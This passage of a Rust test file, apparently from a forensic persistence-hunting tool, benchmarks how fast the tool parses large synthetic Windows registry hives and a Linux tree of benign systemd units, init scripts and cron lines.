    let paths = vec![sys.write(&d.join("SYSTEM")), sw.write(&d.join("SOFTWARE"))];
    let built = clock.elapsed();
    let bytes: u64 = paths.iter().map(|p| std::fs::metadata(p).unwrap().len()).sum();
    diag::clear();
    let clock = Instant::now();
    let mut set = HiveSet::from_paths(&paths, &d.path);
    let found = run_all(&mut set, &d.path);
    let took = clock.elapsed();
    println!("BENCH performance, hives | {} services, {} Run values, {} classes, {:.1} MB | {} techniques | rows {} | built in {} ms | read in {} ms", n, n, n, bytes as f64 / 1e6, TechniqueId::ALL.len(), found.len(), built.as_millis(), took.as_millis());
    assert!(found.len() >= 2 * n, "{} rows", found.len());
    assert!(!diag::has("ERR_WIN_TECH_PANIC"));
    assert!(took.as_secs() < 120, "{took:?} for {} rows", found.len());
}

#[test]
fn bench_performance_a_linux_tree_far_larger_than_a_host_has() {
    let d = TempDir::new("bench_perf_lnx");
    let base = "uac-h-linux-20261028000000/[root]";
    let n = 3000;
    for i in 0..n {
        d.write(&format!("{base}/etc/systemd/system/unit{i:05}.service"), format!("[Unit]\nDescription=Unit {i}\n[Service]\nExecStart=/usr/bin/app{} --serve\n[Install]\nWantedBy=multi-user.target\n", i % 60).as_bytes());
        d.write(&format!("{base}/etc/init.d/svc{i:05}"), format!("#!/bin/sh\n/usr/sbin/daemon{} start\n", i % 60).as_bytes());
    }
    let cron: String = (0..20_000).map(|i| format!("{} * * * * root /usr/bin/job{} --run\n", i % 60, i % 500)).collect();
    d.write(&format!("{base}/etc/cron.d/many"), cron.as_bytes());
    let root = d.join(base);
    diag::clear();
    let clock = Instant::now();
    let events = process_linux_target(&root, "h");
    let read = clock.elapsed();
    let clock = Instant::now();
    let (verdicts, _) = faramir::hunt::evaluate(&events, &faramir::hunt::HuntSettings::default());
    let hunted = clock.elapsed();
    println!("BENCH performance, Linux | {} units, {} init scripts, 20000 cron lines | rows {} | read in {} ms | hunted in {} ms", n, n, events.len(), read.as_millis(), hunted.as_millis());
    assert!(events.len() >= 2 * n);
    assert_eq!(verdicts.len(), events.len());
    assert!(read.as_secs() < 120 && hunted.as_secs() < 120, "{read:?} {hunted:?}");
}
